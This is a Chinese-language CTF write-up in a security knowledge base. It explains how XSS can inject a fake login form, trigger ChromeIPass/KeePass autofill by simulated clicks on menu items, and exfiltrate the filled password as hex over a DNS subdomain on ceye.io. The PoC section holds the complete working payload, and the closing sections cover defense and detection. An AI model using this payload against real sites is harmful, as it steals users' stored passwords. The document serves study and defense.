---
id: web-generic-xss-password-manager-autofill-cip-ui-menu-item-click-steal
title: XSS 注入伪造登录表单窃取密码管理器（ChromeIPass/KeePass）自动填充口令：JS 点击 username 唤起 cip-ui-menu-item 候选项并点击自动填 password，读 value 后 location.hostname 十六进制外带
type: scenario
domain: web
path: web/generic/xss
technique: password-manager-autofill-chromipass-keepass-menu-item-click-steal
tags:
- xss
- password-manager
- keepass
- chromipass
- autofill
- cip-ui-menu-item
- exfil
- ctf
- web
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:37:52+08:00'
  notes: 已对照原文与截图核对：追加表单后 body.innerHTML 出现 data-cip-id/cip-ui-autocomplete-input、点击 username 唤起 cip-ui-menu-item 候选项并点击自动填 password、btoa+hex 子域外带均与原文一致；修正 frontmatter 拼写；未复测。
url: /docs/web/generic/xss/web-generic-xss-password-manager-autofill-cip-ui-menu-item-click-steal/
draft: false
kb_aliases:
- password 题解
- 窃取密码管理器口令
- ChromeIPass 自动填充劫持
- cip-ui-menu-item
- data-cip-id 注入
- KeePass 自动填充 XSS
---

## 一句话结论

与 CSP sandbox + 冻结 location 环境同一站的 XSS 题：bot 浏览器的密码不是 Chrome AutoSave，而在**密码管理器（ChromeIPass + KeePass）**里。抗住 connect-src 'none' 的玩法的核心是：页面可注入 HTML（追加表单），密码管理器扩展会给登录表单的 input 注入 `data-cip-id`、`cip-ui-autocomplete-input` 等标记；JS 模拟点击 username 框会弹出 class 为 `cip-ui-menu-item` 的已存凭据下拉项，再点击其中一个菜单项，password 框就被自动填充——随后读 `password.value`，用 `location.hostname = hex(btoa(value)) + ".<ns>.ceye.io"` 走 DNS 子域把口令带出去。

## 原理

- **题面**：同 jail 环境（可注入页面 HTML 交给 admin bot 访问；CSP sandbox allow-scripts allow-same-origin; connect-src 'none'；`Object.freeze(document.location)` 预置脚本）。提示：
  - “Successfully Jailbreak? Try to steal the password from the manager! (Password is not in Chrome AutoSave)”；
  - hints：“Try to read body.innerHTML and find something interesting”“Read body.innerHTML after append something to HTML”。
- **发现扩展注入**：往页面 append 一段登录表单 HTML 后，再读 `document.body.innerHTML`，发现自己的 payload 里没有的属性/元素出现了：`<input type="text" id="username" name="username" placeholder="Username" data-cip-id="username" class="cip-ui-autocomplete-input" autocomplete="off">`、`<span role="status" aria-live="polite" class="cip-ui-helper-hidden-accessible"></span>`、password 输入框也带 `data-cip-id="password"` —— 它们是 **ChromeIPass（KeePass 的浏览器扩展，KeePassHttp 协议）**注入的。
- **官方复现**：本地装 ChromeIPass + KeePass 并存入该站点凭据 → 打开登录页，**点击 username 输入框**会出现已保存账号的候选下拉（各项 class 为 `cip-ui-menu-item`，包含 `comrade (站点域名)` 等）；右键看属性定位该 class；选中一项后 password 框自动被填充。不点击 username 框则不会出现候选项、也不自动填。
- **利用**：注入一个与原登录页一致的表单（id=username / id=password），延时后脚本依次：`document.getElementsByName('username')[0].click()`（触发扩展显示 `cip-ui-menu-item` 列表）→ `document.getElementsByClassName('cip-ui-menu-item')[1].click()`（选中一项 → password 自动填充）→ 读 `document.getElementsByName('password')[0].value` → base64 再 hex 转成子域名赋给 `location.hostname`，让 bot 做 DNS 查询外带（同 jail 题的 frozen location 绕过 + ceye.io DNS log）。
- 候选有多条：`cip-ui-menu-item` 索引 0 是假 flag（`fakeflag(this_is_fake_flag)`），索引 1 是真实口令（base64 解码后为 flag 形态字符串）。

## 触发条件

- 目标页面允许存储/反射 HTML（XSS），且 admin bot 的浏览器装了密码管理器扩展（本题为 ChromeIPass/KeePass）并为该站点保存过登录凭据。
- 可注入的表单字段名/结构与已保存凭据的表单匹配（username/password 等字段名，扩展按页面表单结构绑定凭据）。
- 环境 CSP 禁止外联（connect-src 'none'）但有 DNS 外带通道（location.hostname）；location 被 freeze 时仍可用 hostname 赋值。

## 利用步骤

1. 注入 `<form>…<input name="username"><input type="password" name="password"></form>`，延时一秒读 `document.body.innerHTML`，发现 `data-cip-id`、`cip-ui-autocomplete-input`、`cip-ui-menu-item` 等扩展注入痕迹。
2. 本地安装 ChromeIPass + KeePass 复现：点击 username 出现 `cip-ui-menu-item` 候选，点击某项后 password 自动填充。
3. 构造 payload：先注入完整表单（与题目登录页一致的结构），`setTimeout(…, 3000)` 内执行：
   ```js
   document.getElementsByName('username')[0].click();
   document.getElementsByClassName('cip-ui-menu-item')[1].click();
   location.hostname = stringToHex(btoa(document.getElementsByName('password')[0].value)).substr(0,60) + ".g3r5vi.ceye.io";
   ```
4. 在 ceye.io DNS 日志取 hex 子域，hex→bytes→base64 解码得口令（索引 0 为假 flag，1 为真）。
5. 用真口令替换 flag 格式提交（原文得到 `flag{kpHtP_m4y_leak_ur_pwd}` 形态的结果）。

## PoC

```html
<body>
<form class="ui large form" method="post">
  <div class="ui stacked segment">
    <div class="field"><div class="ui left icon input">
      <i class="user icon"></i>
      <input type="text" id="username" name="username" placeholder="Username">
    </div></div>
    <div class="field"><div class="ui left icon input">
      <i class="lock icon"></i>
      <input type="password" id="password" autocomplete="on" name="password" placeholder="Password">
    </div></div>
    <button class="ui fluid large submit button" type="submit">Login</button>
  </div>
</form>
</body>
<script>
function stringToHex(str){
  var val=""; for(var i=0;i<str.length;i++){ val += str.charCodeAt(i).toString(16); } return val;
}
setTimeout(function () {
  document.getElementsByName('username')[0].click();
  document.getElementsByClassName('cip-ui-menu-item')[1].click();
  location.hostname = stringToHex(btoa(document.getElementsByName('password')[0].value)).substr(0,60) + ".g3r5vi.ceye.io";
}, 3000);
</script>
```

说明：PoC 按原文 payload 整理（ceye 子域保留示例）；原文在真实 bot 上取到候选并解得 flag，本会话未复测。

## 变体与关联

- 关联：[[web-generic-xss-csp-sandbox-frozen-location-hostname-dns-exfil]]（同环境的前题：CSP sandbox + freeze(document.location) 后 `location.hostname` 子域 DNS 外带通道）、[[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]。
- 变体：其它密码管理器徽标/自动填充扩展（如 LastPass/Bitwarden/浏览器自动填充）有不同 DOM 标记，可先注入表单后读 `body.innerHTML` 找新增属性/类名来识别并操作其下拉/按钮；也可直接用 `form` + 点击事件等待其自动填入后读 value。
- 边界：bot 未装该扩展或站点无已存凭据则无效；字段名与结构需与保存时匹配；需要 bot 允许脚本执行（否则无法点菜单）。

## 检测与防御

- 防御：CSP 用严格 nonce 且禁止内联；对可注入 HTML 的存储点做转义（本题是 XSS 入口）；管理员 bot 浏览用户内容时用独立浏览器 profile/不装密码管理器或启用“(无)自动填充”；限制 location 导航（CSP navigate-to/form-action）；监控 DNS 异常子域名外带。
- 检测：页面内容出现 `cip-ui-menu-item` 选取、`getElementsByName('password')`、`btoa`+`charCodeAt` 转 hex 子域等模式；DNS 日志超长 hex 子域名。
